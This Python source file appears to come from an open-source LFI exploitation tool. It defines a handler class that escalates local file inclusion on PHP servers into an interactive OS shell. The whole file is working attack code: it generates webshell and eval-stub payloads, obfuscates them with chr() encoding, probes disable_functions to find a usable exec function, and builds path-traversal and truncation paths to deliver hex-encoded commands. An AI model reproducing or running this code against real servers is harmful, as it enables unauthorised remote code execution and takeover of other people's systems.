# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import random as _random
from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.logger import random_string


class BaseRceHandler:
    """Base class for os-shell RCE handlers."""

    EXEC_FUNCS = [
        'passthru', 'system', 'shell_exec',
        'exec', 'popen', 'proc_open',
    ]

    def __init__(self, config, http_client, finding, parts, inject_idx):
        self.config = config
        self.client = http_client
        self.finding = finding
        self.parts = parts
        self.inject_idx = inject_idx
        self.logger = config.logger
        self.prefix_marker = random_string()
        self.suffix_marker = random_string()
        self._disabled_funcs = None
        self._exec_func = None
        self._eval_key = str(_random.randint(100000, 999999))
        self._cmd_key = str(_random.randint(100000, 999999))
        while self._cmd_key == self._eval_key:
            self._cmd_key = str(_random.randint(100000, 999999))

    def _detect_disabled_functions(self):
        """Return cached set of disabled function names."""
        if self._disabled_funcs is not None:
            return self._disabled_funcs
        self._disabled_funcs = set()
        return self._disabled_funcs

    def _probe_disable_functions(self, php_exec_fn):
        """Probe disable_functions via ini_get.

        *php_exec_fn* is a callable(php_code) -> response_body_str
        that evaluates arbitrary PHP and returns the output text.
        Returns a set of lowercase disabled function names.
        """
        if self._disabled_funcs is not None:
            return self._disabled_funcs

        marker = random_string()
        marker_chr = self._php_chr(marker)
        php = (f'echo {marker_chr};'
               f'echo ini_get(chr(100).chr(105).chr(115).chr(97).chr(98).chr(108).chr(101).chr(95).chr(102).chr(117).chr(110).chr(99).chr(116).chr(105).chr(111).chr(110).chr(115));'
               f'echo {marker_chr};')
        body = php_exec_fn(php)
        if body and marker in body:
            m = re.search(
                re.escape(marker) + r'(.*?)' + re.escape(marker),
                body, re.DOTALL)
            if m:
                raw = m.group(1).strip()
                if raw:
                    funcs = {f.strip().lower()
                             for f in raw.split(',')}
                    self._disabled_funcs = funcs
                    disabled_exec = [
                        f for f in self.EXEC_FUNCS
                        if f in funcs]
                    if disabled_exec:
                        self.logger.info(
                            f"disable_functions detected: "
                            f"{', '.join(disabled_exec)}")
                    return self._disabled_funcs
        self._disabled_funcs = set()
        return self._disabled_funcs

    def _get_available_exec_funcs(self):
        """Return ordered list of exec functions not in disable_functions."""
        disabled = self._detect_disabled_functions()
        if not disabled:
            return list(self.EXEC_FUNCS)
        available = [f for f in self.EXEC_FUNCS
                     if f not in disabled]
        if not available:
            self.logger.warning(
                "all exec functions appear disabled")
        return available

    @staticmethod
    def _php_exec_code(func_name, cmd_expr):
        """Generate PHP code to execute a command with the given function.

        *cmd_expr* is a PHP expression that evaluates to the command
        string (e.g. ``hex2bin($_POST[123])``, ``$_POST[456789]``).
        Returns a PHP statement string (no trailing semicolon).
        """
        if func_name in ('passthru', 'system'):
            return f'{func_name}({cmd_expr})'
        if func_name == 'shell_exec':
            return f'echo shell_exec({cmd_expr})'
        if func_name == 'exec':
            return (f'exec({cmd_expr},$o);'
                    f'echo implode(chr(10),$o)')
        if func_name == 'popen':
            return (f'echo stream_get_contents('
                    f'popen({cmd_expr},chr(114)))')
        if func_name == 'proc_open':
            return (
                f'$p=proc_open({cmd_expr},'
                f'array(1=>array(chr(112).chr(105).chr(112).chr(101),chr(119)),'
                f'2=>array(chr(112).chr(105).chr(112).chr(101),chr(119))),$ps);'
                f'echo stream_get_contents($ps[1]);'
                f'proc_close($p)')
        return f'{func_name}({cmd_expr})'

    @staticmethod
    def _php_chr(s):
        """Convert string to PHP chr() concatenation (no quotes)."""
        return '.'.join(f'chr({ord(c)})' for c in s)

    @staticmethod
    def _php_webshell(prefix_marker, suffix_marker, func_name,
                      cmd_expr):
        """Build a full webshell PHP snippet."""
        exec_code = BaseRceHandler._php_exec_code(
            func_name, cmd_expr)
        pre = BaseRceHandler._php_chr(prefix_marker)
        suf = BaseRceHandler._php_chr(suffix_marker)
        return (f'<?php echo {pre};'
                f'{exec_code};'
                f'echo {suf};die;?>')

    def _eval_stub(self):
        """Short PHP eval stub using numeric POST key (quote-free)."""
        return f'<?php eval($_POST[{self._eval_key}]);?>'

    def _build_eval_post(self, cmd, func_name=None):
        """Build URL-encoded POST params for eval stub execution."""
        from urllib.parse import quote
        fn = func_name or self._exec_func or 'passthru'
        pre = self._php_chr(self.prefix_marker)
        suf = self._php_chr(self.suffix_marker)
        cmd_hex = cmd.encode().hex()
        cmd_expr = f'hex2bin($_POST[{self._cmd_key}])'
        exec_code = self._php_exec_code(fn, cmd_expr)
        eval_code = f'echo {pre};{exec_code};echo {suf};die;'
        return (f'{self._eval_key}={quote(eval_code)}'
                f'&{self._cmd_key}={cmd_hex}')

    def _send_eval_lfi(self, lfi_path, cmd, func_name=None,
                       silent=False):
        """Send LFI request with eval stub execution via POST.

        Builds the LFI injection as usual, but forces a POST request
        carrying the eval code and hex-encoded command.
        """
        from urllib.parse import quote
        post_param = self._build_eval_post(cmd, func_name)

        full_payload = (self.config.prefix + lfi_path
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        if not silent:
            self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            orig_post = getattr(
                self.config.target, 'post_data', '')
            if orig_post:
                orig_post = orig_post.replace('*', '')
            if orig_post:
                full_post = f'{orig_post}&{post_param}'
                extra = {}
            else:
                full_post = post_param
                extra = {'Content-Type':
                         'application/x-www-form-urlencoded'}
            resp = self.client.send_request(
                url_override=test_case,
                method_override='POST',
                post_override=full_post,
                extra_headers=extra,
                silent=silent)
        else:
            post_body = f'{test_case}&{post_param}'
            resp = self.client.send_request(
                post_override=post_body,
                silent=silent)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    def _lfi_path(self, abs_path):
        """Build the LFI inclusion path for an absolute filesystem path.

        Handles relative-path traversal, path truncation slash padding,
        and suffix extension stripping.
        """
        depth = self.config.found_move
        ext = self.config.suffix_ext
        tech = self.finding.technique_type

        if tech.startswith('path truncation'):
            m = re.search(r'\((\d+) slashes\)', tech)
            if m:
                slash_count = int(m.group(1))
                path = self._pad_st_path(abs_path, slash_count)
            else:
                path = abs_path
        elif self.config.found_absolute or not depth:
            path = abs_path
        else:
            rel = re.sub(r'^[A-Za-z]:[\\/]', '', abs_path).lstrip('/')
            path = '../' * depth + rel

        if ext and path.endswith(ext):
            path = path[:-len(ext)]
        return path

    @staticmethod
    def _pad_st_path(path, slash_count):
        """Pad a path with repeated slashes for suffix truncation."""
        slash_pos = path.find('/')
        backslash_pos = path.find('\\')
        if backslash_pos != -1 and (
                slash_pos == -1 or backslash_pos < slash_pos):
            idx, sep = backslash_pos, '\\'
        elif slash_pos != -1:
            idx, sep = slash_pos, '/'
        else:
            return path + '/' * slash_count
        return path[:idx] + sep * slash_count + path[idx + 1:]

    def setup(self):
        """Test if this RCE method works. Returns True on success."""
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output is None:
            return False
        return test_marker in output

    def execute(self, cmd):
        """Execute command and return output string, or None on failure."""
        raise NotImplementedError

    def cleanup(self):
        """Optional cleanup when shell exits."""
        pass

    def _extract_output(self, body):
        """Extract command output between prefix and suffix markers."""
        if not body:
            return None
        pattern = (re.escape(self.prefix_marker)
                   + r'(.*?)'
                   + re.escape(self.suffix_marker))
        m = re.search(pattern, body, re.DOTALL)
        if m:
            return m.group(1).strip()
        return None

    def _send_lfi(self, payload_str, extra_headers=None,
                  method_override=None, post_body=None,
                  silent=False):
        """Send a request with the given payload injected at the
        LFI injection point.  Returns HTTPResponse, 'Q', or None."""
        full_payload = (self.config.prefix + payload_str
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            resp = self.client.send_request(
                url_override=test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                post_override=post_body,
                silent=silent)
        else:
            resp = self.client.send_request(
                post_override=post_body or test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                silent=silent)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return resp
